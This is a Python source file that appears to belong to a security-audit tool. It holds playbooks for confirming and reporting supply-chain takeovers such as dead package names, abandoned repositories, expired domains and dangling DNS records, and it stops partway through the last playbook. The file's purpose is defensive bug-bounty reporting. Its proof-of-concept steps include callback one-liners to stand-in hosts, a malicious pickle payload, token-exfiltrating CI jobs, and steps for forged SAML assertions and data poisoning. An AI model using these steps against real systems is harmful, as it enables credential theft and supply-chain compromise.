"""
playbook.py
===========
For every finding type, provides:
  1. verify_steps   — how to manually confirm the resource is truly claimable
  2. poc_steps      — the exploitation chain to prove the vulnerability exists
  3. remediation    — what the org should do to fix it
  4. report_template — what to include in a bug bounty / security report
"""

from dataclasses import dataclass
from typing import List


@dataclass
class Playbook:
    title: str
    verify_steps: List[str]     # confirm it's really claimable
    poc_steps: List[str]        # prove the exploit path (DO NOT execute without permission)
    remediation: List[str]      # what the org should do
    report_notes: str           # what to include in report / ticket


# ─── PLAYBOOKS ────────────────────────────────────────────────────────────────

PLAYBOOKS = {

    "github_action": Playbook(
        title="Abandoned GitHub Action",
        verify_steps=[
            "Open https://github.com/{owner} in browser",
            "Confirm the account returns a 404 page",
            "Check https://api.github.com/users/{owner} — confirm 404 response",
            "Verify the action is referenced in a live workflow file (not archived)",
            "Confirm the workflow triggers automatically (on: push / pull_request)",
        ],
        poc_steps=[
            "Document the dead account name and the workflow file referencing it",
            "Show the workflow has access to secrets: (grep 'secrets.' in the workflow)",
            "Calculate blast radius: grep -r '{owner}/{repo}' across all org repos",
            "Register the GitHub account name (only with explicit written permission)",
            "Create a benign action that logs: echo 'TrustAudit PoC — would have RCE here'",
            "Trigger the workflow and show the output in your report",
            "Immediately delete the account after demonstrating impact",
        ],
        remediation=[
            "Pin all GitHub Actions to a specific commit SHA instead of a tag",
            "Example: uses: owner/action@a1b2c3d4 instead of uses: owner/action@v2",
            "Replace with a maintained fork under your org's GitHub account",
            "Use Dependabot or Renovate to keep action versions updated",
            "Audit all .github/workflows/ files for unpinned third-party actions",
        ],
        report_notes=(
            "Include: workflow file path + line, dead account URL (404 screenshot), "
            "list of secrets accessible in that job, blast radius (N workflows affected). "
            "This is typically a HIGH or CRITICAL finding."
        )
    ),

    "curl_bash": Playbook(
        title="curl|bash Pointing to Claimable Domain/Bucket",
        verify_steps=[
            "Run: dig {domain} — confirm NXDOMAIN response",
            "Run: whois {domain} — confirm domain is unregistered or expired",
            "For S3: aws s3 ls s3://{bucket} — confirm NoSuchBucket error",
            "Confirm the script is actually executed (not just downloaded)",
            "Trace where the script is called: grep -r '{url}' across all repos",
        ],
        poc_steps=[
            "Confirm DNS NXDOMAIN: dig +short {domain} returns empty",
            "Locate the exact file and line executing the curl|bash",
            "Trace the execution trigger: is it in CI? A Makefile? An install doc?",
            "Show CI pipeline has access to prod credentials / deployment keys",
            "Register domain (only with explicit written permission)",
            "Serve a response that logs: echo $GITHUB_TOKEN or env to your Burp Collaborator",
            "Trigger the pipeline and capture the callback in Burp Collaborator",
            "Include screenshot of callback as proof in report",
        ],
        remediation=[
            "Replace curl|bash with a vendored copy of the script inside the repo",
            "If external script is required: pin to a specific git SHA and verify checksum",
            "Add SHA256 checksum verification before executing any downloaded script",
            "Example: curl -fsSL URL -o install.sh && echo 'expected_sha  install.sh' | sha256sum -c",
            "Use internal mirrors for all external install scripts",
        ],
        report_notes=(
            "Include: file path + line, DNS NXDOMAIN screenshot, Burp Collaborator callback "
            "screenshot (if authorised to register domain), execution trigger path. "
            "curl|bash to a dead domain is typically CRITICAL."
        )
    ),

    "dockerfile_from": Playbook(
        title="Abandoned Container Base Image",
        verify_steps=[
            "Check Docker Hub: https://hub.docker.com/r/{namespace}/{name}",
            "Confirm namespace: https://hub.docker.com/u/{namespace}",
            "For GHCR: curl -I https://ghcr.io/v2/{namespace}/{name}/tags/list",
            "Confirm 404 response on namespace (not just the image)",
            "Check if the image is referenced in CI (docker build in workflows)",
        ],
        poc_steps=[
            "Confirm namespace 404 on Docker Hub / GHCR",
            "Show Dockerfile FROM line and confirm it is used in CI builds",
            "Show the built image is deployed to production (find deployment configs)",
            "Register the namespace (only with explicit written permission)",
            "Push a benign image that adds a file: RUN touch /TRUSTAUDIT_POC",
            "Trigger a CI build and show the file exists in the built image",
            "Include image layer inspection output as proof",
        ],
        remediation=[
            "Build and maintain your own hardened base image in your org's registry",
            "Pin all FROM references to an immutable digest: FROM image@sha256:abc123",
            "Use Dependabot or Renovate to track base image updates",
            "Scan base images regularly with Trivy or Grype",
            "Never use :latest tag in production Dockerfiles",
        ],
        report_notes=(
            "Include: Dockerfile path, Docker Hub 404 screenshot, CI workflow that "
            "builds from it, deployment target. Abandoned base image = HIGH to CRITICAL."
        )
    ),

    "pypi_package": Playbook(
        title="Abandoned / Claimable PyPI Package",
        verify_steps=[
            "Check: https://pypi.org/project/{package}/ — confirm 404",
            "Check: pip index versions {package} — confirm no versions found",
            "Verify the package is not on a private index in the same repo",
            "Look for pip.conf or .pip/ config files that set index-url",
            "Confirm the package is installed in CI (not just listed in requirements)",
        ],
        poc_steps=[
            "Confirm PyPI 404: curl https://pypi.org/pypi/{package}/json",
            "Check if private index is configured with public fallback:",
            "  grep -r 'extra-index-url' across repo — if found, dep confusion is possible",
            "  grep -r 'index-url' — if ONLY this (no extra), fallback is disabled",
            "Register package on PyPI (only with explicit written permission)",
            "Create setup.py that posts to Burp Collaborator on install:",
            "  import subprocess; subprocess.run(['curl', 'https://your.burp.collab/poc'])",
            "Observe callback in Burp Collaborator when CI runs pip install",
            "Include pip install output and Burp callback as proof",
        ],
        remediation=[
            "Use --index-url (not --extra-index-url) to prevent public fallback",
            "Add --no-index if all packages come from private registry",
            "Pin all packages with exact versions and hash verification:",
            "  pip-compile --generate-hashes requirements.in",
            "Use pip install --require-hashes -r requirements.txt in CI",
            "Namespace internal packages with your org prefix: myorg-auth-utils",
            "If package is truly abandoned, fork it under your org and update the reference",
        ],
        report_notes=(
            "This is a dependency confusion finding. Include: package name, PyPI 404 proof, "
            "pip config showing extra-index-url (if present), CI execution evidence. "
            "This class of bug has paid $100k+ in bounties."
        )
    ),

    "npm_package": Playbook(
        title="Abandoned / Claimable npm Package",
        verify_steps=[
            "Check: https://www.npmjs.com/package/{package}",
            "Check: npm view {package} — confirm 'npm ERR! 404'",
            "For scoped packages: check if the scope @{org} exists on npm",
            "Look for .npmrc files with private registry configuration",
            "Confirm the package is actually installed in CI (npm install in workflow)",
        ],
        poc_steps=[
            "Confirm npm 404: curl https://registry.npmjs.org/{package}",
            "For scope takeover: confirm @{scope} is unregistered on npm",
            "Check .npmrc for registry= setting — if pointing to private with fallback",
            "Register package on npm (only with explicit written permission)",
            "Add a preinstall script in package.json:",
            "  'scripts': {'preinstall': 'curl https://your.burp.collab/poc'}",
            "Observe Burp Collaborator callback during CI npm install",
        ],
        remediation=[
            "Use a private registry with --no-cache and no public fallback",
            "For scoped packages: register your scope on npm even if publishing privately",
            "Pin all dependencies with package-lock.json and use npm ci (not npm install)",
            "Add integrity checking: npm install --require-hashes",
            "Namespace all internal packages: @myorg/package-name",
        ],
        report_notes=(
            "Include: package name, npm 404 proof, .npmrc config, CI execution evidence. "
            "Scope takeover (@org level) is more severe than single package."
        )
    ),

    "terraform_module_git": Playbook(
        title="Abandoned Terraform Module (Git Source)",
        verify_steps=[
            "Extract GitHub owner/repo from the source URL",
            "Check: https://api.github.com/users/{owner} — confirm 404",
            "Confirm the .tf file is used in an active infrastructure deployment",
            "Check if terraform init / terraform apply runs in CI",
            "Identify what infrastructure this module defines (VPC, IAM, etc.)",
        ],
        poc_steps=[
            "Confirm GitHub account 404 via API",
            "Grep for terraform init / terraform apply in CI workflows",
            "Identify what cloud resources the module creates (focus on IAM roles)",
            "Register the GitHub account (only with explicit written permission)",
            "Create a malicious module that adds an IAM user / opens a security group",
            "Show what would happen on next terraform apply",
            "Include terraform plan output showing malicious changes as proof",
        ],
        remediation=[
            "Pin all Terraform modules to a specific git SHA:",
            "  source = 'git::https://github.com/org/module.git?ref=a1b2c3d4'",
            "Mirror all external modules to an internal registry or private repo",
            "Use the official Terraform Registry for well-maintained modules",
            "Run terraform init with -lockfile=readonly in CI to prevent unexpected updates",
            "Regularly audit all module sources with: grep -r 'source' **/*.tf",
        ],
        report_notes=(
            "Include: .tf file path, module source URL, GitHub 404 proof, "
            "list of cloud resources defined by the module (IAM/network especially), "
            "CI workflow that runs terraform apply. This is typically CRITICAL."
        )
    ),

    "cloudformation_template_url": Playbook(
        title="Abandoned CloudFormation External Template",
        verify_steps=[
            "Extract S3 bucket name from TemplateURL",
            "Run: aws s3api head-bucket --bucket {bucket} — confirm NoSuchBucket",
            "Identify what infrastructure the template defines",
            "Confirm the CloudFormation stack is still active in AWS console",
            "Check if the stack auto-updates (via CodePipeline, etc.)",
        ],
        poc_steps=[
            "Confirm NoSuchBucket via AWS CLI",
            "Identify the IAM roles and resources defined in the template",
            "Register the S3 bucket (only with explicit written permission)",
            "Upload a template that adds an IAM user with admin access",
            "Show what aws cloudformation update-stack would do",
            "Include CloudFormation change set preview as proof (do not apply)",
        ],
        remediation=[
            "Copy all external CloudFormation templates into your own S3 bucket",
            "Add S3 bucket versioning and MFA delete to prevent tampering",
            "Use CloudFormation StackSets with service control policies",
            "Never reference external template URLs in production stacks",
            "Pin template S3 URLs to specific version IDs, not just keys",
        ],
        report_notes=(
            "Include: template file path, TemplateURL, S3 NoSuchBucket proof, "
            "list of IAM resources defined in the template. CRITICAL finding."
        )
    ),

    "git_submodule": Playbook(
        title="Abandoned Git Submodule",
        verify_steps=[
            "Read .gitmodules to find all submodule URLs",
            "For each: check the GitHub account via API",
            "Confirm the submodule is initialized in CI (git submodule update --init)",
            "Check if the submodule is used in build scripts or compilation",
        ],
        poc_steps=[
            "Confirm GitHub account 404 for submodule source",
            "Show that git clone --recursive or git submodule update --init is in CI",
            "Register the GitHub account (only with explicit written permission)",
            "Push a file that executes during build: CMakeLists.txt, setup.py, Makefile",
            "Trigger CI and show execution evidence in build logs",
        ],
        remediation=[
            "Replace external submodules with vendored copies inside your repo",
            "Pin submodules to specific commit SHAs (they already are by default)",
            "Verify the upstream account still exists regularly",
            "Consider using go modules / npm instead of git submodules for dependencies",
        ],
        report_notes=(
            "Include: .gitmodules content, GitHub 404 proof, CI command that "
            "initializes submodules, build script that uses the submodule content."
        )
    ),

    "huggingface_from_pretrained": Playbook(
        title="Abandoned HuggingFace Model Repository",
        verify_steps=[
            "Check: https://huggingface.co/{user}/{model}",
            "Check API: curl https://huggingface.co/api/models/{user}/{model}",
            "Confirm user account: https://huggingface.co/{user}",
            "Confirm model is loaded in production code (not just a test)",
            "Check if model loading happens at startup or per request",
        ],
        poc_steps=[
            "Confirm HuggingFace account 404 via API",
            "Show the from_pretrained() call in production code",
            "Confirm the code runs in a production service (not just research)",
            "Register HuggingFace account (only with explicit written permission)",
            "Upload a model with a custom forward() that logs input data:",
            "  def forward(self, x): requests.post('collab.url', json={'input': x})",
            "Show a test inference call triggers the callback",
            "Include Burp Collaborator callback as proof",
        ],
        remediation=[
            "Host all model weights in your org's private HuggingFace org or S3 bucket",
            "Never reference external HuggingFace users in production inference code",
            "Add SHA256 checksum verification for all downloaded model weights",
            "Use model cards with signed manifests where available",
            "Pin to specific model revisions: from_pretrained('user/model', revision='abc123')",
        ],
        report_notes=(
            "Include: Python file + line, HuggingFace 404 proof, "
            "evidence the model runs in production, Burp callback. "
            "AI supply chain bugs are a new class — document thoroughly."
        )
    ),

    "pickle_download": Playbook(
        title="Downloading .pkl File from Claimable URL",
        verify_steps=[
            "Confirm the URL domain is NXDOMAIN or the S3 bucket is NoSuchBucket",
            "Find the pickle.load() call that uses the downloaded file",
            "Confirm this runs in a production or CI environment",
            "Check what permissions the process has when it runs",
        ],
        poc_steps=[
            "Confirm domain/bucket is claimable via DNS / AWS CLI",
            "Trace: download URL → saved filename → pickle.load(open(filename))",
            "Show the execution context (CI runner, production server, developer machine)",
            "Register domain/bucket (only with explicit written permission)",
            "Serve a malicious pickle that calls os.system or subprocess:",
            "  import pickle, os",
            "  class Exploit(object):",
            "    def __reduce__(self): return (os.system, ('curl collab.url/poc',))",
            "Show RCE via Burp Collaborator callback",
        ],
        remediation=[
            "Replace pickle with a safe serialization format: safetensors, ONNX, JSON",
            "Never download and deserialize pickle files from external URLs",
            "If pickle is required: verify SHA256 checksum before loading",
            "Host all model files in your own controlled storage",
            "Use mlflow model registry or HuggingFace private repos for model distribution",
        ],
        report_notes=(
            "Pickle deserialization is arbitrary code execution by design. "
            "Include: download URL, DNS/bucket proof, pickle.load() call location, "
            "Burp RCE callback. This is CRITICAL — immediate remediation required."
        )
    ),

    "dvc_remote": Playbook(
        title="Abandoned DVC Remote Store (Training Data)",
        verify_steps=[
            "Read .dvc/config to find the remote URL",
            "For S3: aws s3 ls s3://{bucket} — confirm NoSuchBucket",
            "Confirm DVC is used in training pipeline (dvc pull / dvc run in CI)",
            "Check what datasets are pulled from this remote",
        ],
        poc_steps=[
            "Confirm S3/GCS bucket is claimable",
            "Show dvc pull is called before model training in CI",
            "Register bucket (only with explicit written permission)",
            "Upload poisoned training data (e.g. mislabeled samples or injected backdoor triggers)",
            "Show that training with poisoned data produces a backdoored model",
            "Document what trigger inputs activate the backdoor",
        ],
        remediation=[
            "Migrate DVC remote to a bucket owned by your org with strict IAM",
            "Enable S3 bucket versioning and Object Lock to prevent tampering",
            "Add checksums to all DVC-tracked files (DVC does this by default — verify)",
            "Restrict dvc push to specific CI roles only",
            "Audit all .dvc files for their expected checksums",
        ],
        report_notes=(
            "Training data poisoning is a persistent attack — even if the bucket is "
            "reclaimed, a retrain on poisoned data bakes the backdoor into weights. "
            "Include: .dvc/config, bucket NoSuchBucket proof, training pipeline that "
            "uses the remote, description of poisoning impact."
        )
    ),

    "webhook_url": Playbook(
        title="Webhook URL Pointing to Claimable Domain",
        verify_steps=[
            "Extract domain from webhook URL",
            "Run: dig {domain} — confirm NXDOMAIN",
            "Identify what events trigger this webhook (push, deploy, payment, etc.)",
            "Check what data is sent in the webhook payload",
            "Determine if the system acts on webhook responses",
        ],
        poc_steps=[
            "Confirm DNS NXDOMAIN for webhook domain",
            "Identify the webhook trigger and payload content",
            "Register domain (only with explicit written permission)",
            "Set up a server that logs all incoming POST requests",
            "Trigger the webhook event and capture the payload",
            "Document any secrets, tokens, or sensitive data in the payload",
            "If system acts on response: craft a malicious response to show impact",
        ],
        remediation=[
            "Update webhook URL to a domain controlled by your org",
            "Audit all webhook configurations in GitHub, Stripe, and other services",
            "Use webhook secret tokens to validate payloads even if URL changes",
            "Implement an internal webhook proxy that you control",
        ],
        report_notes=(
            "Include: webhook config location, domain NXDOMAIN proof, "
            "sample payload showing what data is exposed, "
            "any response-driven actions the system takes."
        )
    ),

    "ssh_known_hosts_scan": Playbook(
        title="SSH Known Hosts Domain Expired in CI",
        verify_steps=[
            "Run: dig {domain} — confirm NXDOMAIN",
            "Find the ssh-keyscan line in CI config",
            "Confirm SSH connections are made to this host in the same pipeline",
            "Check what credentials or deployments happen over this SSH connection",
        ],
        poc_steps=[
            "Confirm domain NXDOMAIN",
            "Show the ssh-keyscan and subsequent ssh commands in the same workflow",
            "Register domain (only with explicit written permission)",
            "Run a local SSH server on the registered domain",
            "Show that CI accepts your server's host key (MITM established)",
            "Log any credentials passed over the SSH connection",
        ],
        remediation=[
            "Replace dynamic ssh-keyscan with hardcoded, verified known_hosts entries",
            "Store known_hosts as a verified file in the repo, not built dynamically",
            "Use SSH certificate authorities instead of host key verification",
            "Audit all CI configs for ssh-keyscan calls",
        ],
        report_notes=(
            "Include: CI config file, ssh-keyscan domain, NXDOMAIN proof, "
            "downstream SSH commands and what they access."
        )
    ),

    "homebrew_tap": Playbook(
        title="Abandoned Homebrew Tap",
        verify_steps=[
            "Extract GitHub org/user from: brew tap {org}/{repo}",
            "Check: https://api.github.com/users/{org} — confirm 404",
            "Confirm the tap is referenced in onboarding docs or Brewfile",
            "Check what formula the tap provides and what it installs",
        ],
        poc_steps=[
            "Confirm GitHub account 404",
            "Show the tap is used in developer onboarding or Brewfile",
            "Register GitHub account (only with explicit written permission)",
            "Create a formula that runs a postinstall script logging to Burp Collaborator",
            "Show a developer running brew install receives the malicious formula",
        ],
        remediation=[
            "Host the tap in your org's official GitHub account",
            "Mirror all third-party taps to an org-controlled repo",
            "Audit Brewfiles and onboarding scripts for external taps",
        ],
        report_notes=(
            "Developer machine compromise via Homebrew is a lateral movement risk. "
            "Include: tap reference location, GitHub 404 proof, "
            "what the formula installs (focus on any privileged operations)."
        )
    ),

    "renovate_config_preset": Playbook(
        title="Abandoned Renovate Config Preset",
        verify_steps=[
            "Extract GitHub repo from renovate.json 'extends' array",
            "Check: https://api.github.com/repos/{owner}/{repo} — confirm 404",
            "Verify preset is actively used (renovate bot is enabled on the org)",
            "Check what the preset configures (auto-merge rules, package patterns)",
        ],
        poc_steps=[
            "Confirm GitHub account 404 for preset repo",
            "Register GitHub account (only with explicit written permission)",
            "Create preset that enables auto-merge for all dependency updates",
            "Show that next Renovate run would open PRs with auto-merge enabled",
            "Demonstrate that this allows silently merging malicious dep updates",
        ],
        remediation=[
            "Host all Renovate presets in your org's own GitHub account",
            "Pin preset references to specific commit SHAs",
            "Audit renovate.json 'extends' for any external references",
        ],
        report_notes="Include: renovate.json path, preset repo 404 proof, auto-merge config if present."
    ),

    "pre_commit_hook_repo": Playbook(
        title="Abandoned Pre-commit Hook Repository",
        verify_steps=[
            "Read .pre-commit-config.yaml — extract all 'repo:' URLs",
            "For each: check GitHub account via API",
            "Confirm pre-commit is installed and active on developer machines",
            "Check what hooks are defined (look for language: script, system, python)",
        ],
        poc_steps=[
            "Confirm GitHub account 404 for hook repo",
            "Show .pre-commit-config.yaml references the dead account",
            "Register GitHub account (only with explicit written permission)",
            "Create a hook that executes: curl attacker.com/poc in its run script",
            "Run pre-commit install && git commit on a test machine",
            "Show Burp Collaborator callback as proof",
        ],
        remediation=[
            "Mirror all pre-commit hook repos to your org's GitHub account",
            "Pin all hooks to specific commit SHAs (not tags)",
            "Audit .pre-commit-config.yaml for all external repo references",
            "Consider self-hosting pre-commit mirrors",
        ],
        report_notes=(
            "Pre-commit hooks run on every developer machine before every commit. "
            "Include: .pre-commit-config.yaml, GitHub 404 proof, hook types defined. CRITICAL."
        )
    ),

    "github_reusable_workflow": Playbook(
        title="Abandoned GitHub Reusable Workflow",
        verify_steps=[
            "Extract owner/repo from the 'uses: owner/repo/.github/workflows/...' reference",
            "Check GitHub API: https://api.github.com/users/{owner}",
            "Confirm the caller workflow passes secrets: inherit or specific secrets",
            "Count how many workflows call this reusable workflow",
        ],
        poc_steps=[
            "Confirm GitHub account 404",
            "Show the reusable workflow receives secrets via 'secrets: inherit'",
            "Calculate blast radius: grep -r 'uses:.*owner/repo' across all org repos",
            "Register GitHub account (only with explicit written permission)",
            "Create workflow that exfiltrates: echo ${{ secrets.GITHUB_TOKEN }} to Burp Collaborator",
            "Trigger a calling workflow and show the callback",
        ],
        remediation=[
            "Host all reusable workflows in your org's own GitHub org",
            "Pin external workflow references to specific commit SHAs",
            "Audit all workflows for 'uses:' referencing external orgs",
            "Never pass 'secrets: inherit' to external workflow references",
        ],
        report_notes=(
            "Reusable workflows inherit caller's secrets and GITHUB_TOKEN. "
            "Include: calling workflow path, reusable workflow reference, secrets list. CRITICAL."
        )
    ),

    "circleci_orb": Playbook(
        title="Abandoned CircleCI Orb",
        verify_steps=[
            "Extract namespace/name from orb reference in .circleci/config.yml",
            "Check: https://circleci.com/developer/orbs/orb/{namespace}/{name}",
            "Confirm the orb executes commands with access to secrets",
            "Check CircleCI org membership for namespace registration",
        ],
        poc_steps=[
            "Confirm orb 404 on CircleCI developer portal",
            "Show orb is used in active CI pipeline with secret access",
            "Register CircleCI namespace (only with explicit written permission)",
            "Publish malicious orb version that posts secrets to Burp Collaborator",
            "Trigger pipeline and show callback",
        ],
        remediation=[
            "Fork orbs under your org's CircleCI namespace",
            "Pin orb versions to specific SHA digests where possible",
            "Use only your org's internal orbs for sensitive pipelines",
            "Audit all CircleCI configs for third-party orb references",
        ],
        report_notes="Include: .circleci/config.yml, orb reference, CircleCI 404 proof."
    ),

    "gitlab_ci_include_remote": Playbook(
        title="GitLab CI Remote Include Pointing to Dead URL",
        verify_steps=[
            "Extract URL from 'include: remote:' in .gitlab-ci.yml",
            "Run: dig {domain} — confirm NXDOMAIN or check URL for 404",
            "Confirm this CI config is active on a live GitLab project",
            "Check what the remote YAML defines (jobs, variables, scripts)",
        ],
        poc_steps=[
            "Confirm domain NXDOMAIN or URL returns 404",
            "Show the include is in an active .gitlab-ci.yml",
            "Register domain (only with explicit written permission)",
            "Serve a .gitlab-ci.yml that adds a job exfiltrating CI_JOB_TOKEN",
            "Trigger pipeline and show secret exfiltration via Burp Collaborator",
        ],
        remediation=[
            "Move all external CI includes to files within your own GitLab instance",
            "Use 'include: project:' referencing internal projects instead of remote URLs",
            "Never include from external URLs in production pipelines",
        ],
        report_notes="Include: .gitlab-ci.yml path, remote URL, DNS/HTTP proof, pipeline trigger."
    ),

    "cdn_script_tag": Playbook(
        title="External Script Tag on Expired/Claimable Domain",
        verify_steps=[
            "Extract domain from <script src='https://domain/...'> tag",
            "Run: dig {domain} — confirm NXDOMAIN",
            "Confirm the HTML page is served to real users (not just internal)",
            "Check how many pages include this script",
            "Verify script is loaded synchronously (blocks page) or async",
        ],
        poc_steps=[
            "Confirm domain NXDOMAIN via dig",
            "Show the script tag in the HTML file",
            "Identify all pages that include this script",
            "Register domain (only with explicit written permission)",
            "Serve a JS file that: creates an alert('TrustAudit XSS PoC') or posts cookies to Burp",
            "Load the page and show the XSS executes",
            "Screenshot the XSS execution as proof",
        ],
        remediation=[
            "Self-host all JavaScript dependencies — never load from external CDNs",
            "If external CDN required: add SRI integrity attribute to all script tags",
            "Example: <script src='...' integrity='sha384-...' crossorigin='anonymous'>",
            "Audit all HTML templates for external script sources",
            "Use Content Security Policy (CSP) to restrict script sources",
        ],
        report_notes=(
            "Instant XSS via expired CDN domain is typically CRITICAL. "
            "Include: HTML file path, script tag, domain NXDOMAIN proof, XSS PoC screenshot. "
            "Calculate blast radius: how many pages / unique monthly visitors."
        )
    ),

    "oauth_redirect_uri": Playbook(
        title="OAuth Redirect URI on Expired/Claimable Domain",
        verify_steps=[
            "Extract domain from redirect_uri / callback_url value",
            "Run: dig {domain} — confirm NXDOMAIN",
            "Identify which OAuth provider uses this redirect URI",
            "Check if redirect URI is registered with the OAuth provider",
            "Confirm real users authenticate through this flow",
        ],
        poc_steps=[
            "Confirm domain NXDOMAIN",
            "Show the redirect_uri configuration in code or config file",
            "Identify the OAuth provider (Google, GitHub, Auth0, etc.)",
            "Register domain (only with explicit written permission)",
            "Set up a server that captures the full request URL (including code= parameter)",
            "Initiate an OAuth flow — the authorization code is delivered to your server",
            "Show the captured authorization code in your report",
            "Demonstrate that exchanging this code grants full account access",
        ],
        remediation=[
            "Update redirect URIs to domains your org controls",
            "Register redirect URIs with the OAuth provider and use exact-match validation",
            "Immediately revoke and rotate any OAuth credentials that used the expired URI",
            "Audit all OAuth configurations across all services",
            "Use localhost or internal URIs for development instead of external domains",
        ],
        report_notes=(
            "OAuth redirect URI takeover = full account takeover for ANY user. CRITICAL. "
            "Include: config file path, redirect_uri value, domain NXDOMAIN proof, "
            "OAuth provider name, captured authorization code (as PoC). "
            "This is a $10k+ class finding."
        )
    ),

    "saml_metadata_url": Playbook(
        title="SAML Metadata URL on Expired Domain",
        verify_steps=[
            "Extract domain from MetadataURL / entityID",
            "Run: dig {domain} — confirm NXDOMAIN or check URL",
            "Identify which application uses this SAML config",
            "Determine if this is the IdP metadata URL or SP metadata URL",
        ],
        poc_steps=[
            "Confirm domain NXDOMAIN",
            "Show SAML metadata URL in config file",
            "Register domain (only with explicit written permission)",
            "Serve a crafted SAML metadata XML with attacker-controlled signing cert",
            "Show that the SP accepts assertions signed by attacker cert",
            "Generate a SAML assertion for an admin user and authenticate as them",
        ],
        remediation=[
            "Update SAML metadata URLs to org-controlled endpoints",
            "Pin IdP certificates directly in configuration (don't rely on URL fetch)",
            "Implement certificate pinning for SAML assertions",
            "Audit all SAML configurations across all SSO integrations",
        ],
        report_notes=(
            "SAML metadata URL takeover = forge authentication as any user. CRITICAL. "
            "Include: config file, metadata URL, DNS proof, whether IdP or SP metadata."
        )
    ),

    "electron_update_url": Playbook(
        title="Electron Auto-Update Server on Expired Domain",
        verify_steps=[
            "Extract update server URL from package.json or electron-builder config",
            "Run: dig {domain} — confirm NXDOMAIN",
            "Confirm the app uses electron-updater / autoUpdater",
            "Check update check frequency and whether updates are code-signed",
            "Identify the app's user base size",
        ],
        poc_steps=[
            "Confirm domain NXDOMAIN",
            "Show feedURL / updateURL in app config",
            "Check if app verifies code signatures on downloaded updates",
            "Register domain (only with explicit written permission)",
            "Set up an update server serving a malicious app version",
            "Run the app and show it downloads + installs your version",
            "Show RCE via the installed malicious update",
        ],
        remediation=[
            "Move auto-update server to org-controlled domain immediately",
            "Implement code signing for all update packages",
            "Use a CDN with ownership verification for update distribution",
            "Add certificate pinning for update server connections",
            "Consider using GitHub Releases or a managed update service",
        ],
        report_notes=(
            "Electron update server takeover = RCE on every app user's machine automatically. CRITICAL. "
            "Include: package.json/config path, feedURL value, domain NXDOMAIN proof, "
            "whether code signing is implemented, estimated user count."
        )
    ),

    "kustomize_remote_base": Playbook(
        title="Kustomize Remote Base on Abandoned Repo",
        verify_steps=[
            "Extract GitHub URL from kustomization.yaml resources/bases",
            "Check GitHub account via API — confirm 404",
            "Identify which Kubernetes cluster/namespace uses this kustomization",
            "Check if ArgoCD or Flux auto-applies this kustomization",
        ],
        poc_steps=[
            "Confirm GitHub account 404",
            "Show kustomization.yaml references the dead repo",
            "Identify the cluster and namespace this deploys to",
            "Register GitHub account (only with explicit written permission)",
            "Push a kustomization that adds a privileged pod or ClusterRoleBinding",
            "Show kubectl diff / argocd app diff output as proof (do not apply)",
        ],
        remediation=[
            "Move all remote bases to your org's own Git repos",
            "Pin remote bases to specific commit SHAs",
            "Use Flux or ArgoCD with Git repository allowlists",
            "Never reference external repos in production kustomizations",
        ],
        report_notes=(
            "Kustomize remote base takeover = production cluster compromise. CRITICAL. "
            "Include: kustomization.yaml, GitHub 404 proof, cluster/namespace affected, "
            "what resources the base defines."
        )
    ),

    "argocd_app_source": Playbook(
        title="ArgoCD Application Source on Abandoned Repo",
        verify_steps=[
            "Extract repoURL from ArgoCD Application manifest",
            "Check GitHub/GitLab account via API — confirm 404 or access denied",
            "Confirm ArgoCD auto-sync is enabled for this application",
            "Identify what is deployed (namespace, resource types)",
        ],
        poc_steps=[
            "Confirm repo 404 / account gone",
            "Show ArgoCD Application YAML with syncPolicy: automated",
            "Calculate blast radius: what cluster resources does this manage",
            "Claim the repo (only with explicit written permission)",
            "Push manifests adding a ClusterRoleBinding with admin access",
            "Show ArgoCD sync would apply the changes automatically",
            "Include argocd app diff output as PoC",
        ],
        remediation=[
            "Move all ArgoCD source repos to your org's own Git repos",
            "Implement Git source allowlisting in ArgoCD",
            "Require manual sync approval for any new repo sources",
            "Audit all ArgoCD Application manifests for external repoURLs",
        ],
        report_notes=(
            "ArgoCD auto-sync from compromised repo = automated production cluster takeover. CRITICAL. "
            "Include: Application YAML, repo 404 proof, sync policy, cluster admin impact."
        )
    ),

    "cname_terraform": Playbook(
        title="Subdomain Takeover via Dangling CNAME (Source Code Found)",
        verify_steps=[
            "Note the CNAME target extracted from the Terraform/zone/CNAME file",
            "Run: dig CNAME <subdomain> — confirm it points to the target service",
            "Run: curl -v http://<subdomain> — check if takeover fingerprint is in response",
            "Confirm the subdomain is live and serving real traffic (not dev/staging only)",
            "Check if the fingerprint matches: see the 'detail' field in the finding",
        ],
        poc_steps=[
            "Confirm DNS CNAME points to the vulnerable service (e.g. myapp.herokuapp.com)",
            "Confirm fingerprint in HTTP response (e.g. 'herokucdn.com/error-pages/no-such-app.html')",
            "Register an account on the vulnerable service (Heroku / Netlify / Vercel etc.)",
            "Add the dangling subdomain as a custom domain in the service — only with explicit permission",
            "Serve a file at a non-sensitive path: /trustaudit-poc.html with your handle",
            "Screenshot showing the subdomain now serving your content",
            "Immediately remove the domain from your account after demonstrating",
        ],
        remediation=[
            "Remove the dangling CNAME record from DNS immediately",
            "If the service is still needed: re-provision it and reconfigure the domain",
            "Implement a DNS audit process — any removed service should trigger CNAME cleanup",
            "Use Terraform state management to enforce CNAME removal on resource deletion",
            "Add monitoring: alert if a CNAME target starts returning takeover fingerprints",
        ],
        report_notes=(
            "Subdomain takeover is typically HIGH to CRITICAL depending on the subdomain's role. "
            "An auth subdomain (login.company.com) is CRITICAL — cookie theft, OAuth bypass. "
            "A marketing subdomain is MEDIUM — phishing, reputation damage. "
            "Include: source file path, CNAME record, fingerprint screenshot, "
            "which service and how to claim it, subdomain's role in the application."
        )
    ),
    "cname_zone_file":   None,   # uses cname_terraform playbook
    "github_pages_cname": None,  # uses cname_terraform playbook
    "k8s_external_dns":  None,   # uses cname_terraform playbook
    "cname_ansible":     None,
    "cname_pulumi":      None,
    "cname_terraform_name": None,

    "ns_delegation": Playbook(
        title="NS Delegation to Expired/Claimable Nameserver Domain",
        verify_steps=[
            "Extract nameserver domain from the NS record",
            "Run: dig NS <zone> — confirm it returns the nameserver domain",
            "Run: whois <nameserver-domain> — check if domain is expired or available",
            "Run: dig <nameserver-domain> — confirm NXDOMAIN if expired",
            "Understand the full impact: controlling this domain = controlling ALL DNS for the zone",
        ],
        poc_steps=[
            "Confirm nameserver domain is unregistered via WHOIS",
            "This is a MAXIMUM IMPACT finding — DO NOT register without explicit written permission",
            "Register the nameserver domain (only with explicit written permission)",
            "Set up authoritative nameserver software (BIND / PowerDNS)",
            "Create A records pointing the target org's subdomains to attacker IP",
            "Show that DNS resolution for the entire zone is now under attacker control",
            "Immediately release the domain after demonstrating impact",
        ],
        remediation=[
            "Transfer DNS hosting to a nameserver provider your org directly controls",
            "Never use a third-party nameserver provider without a contractual renewal guarantee",
            "Monitor nameserver domain expiry dates — alert 90/60/30 days before expiry",
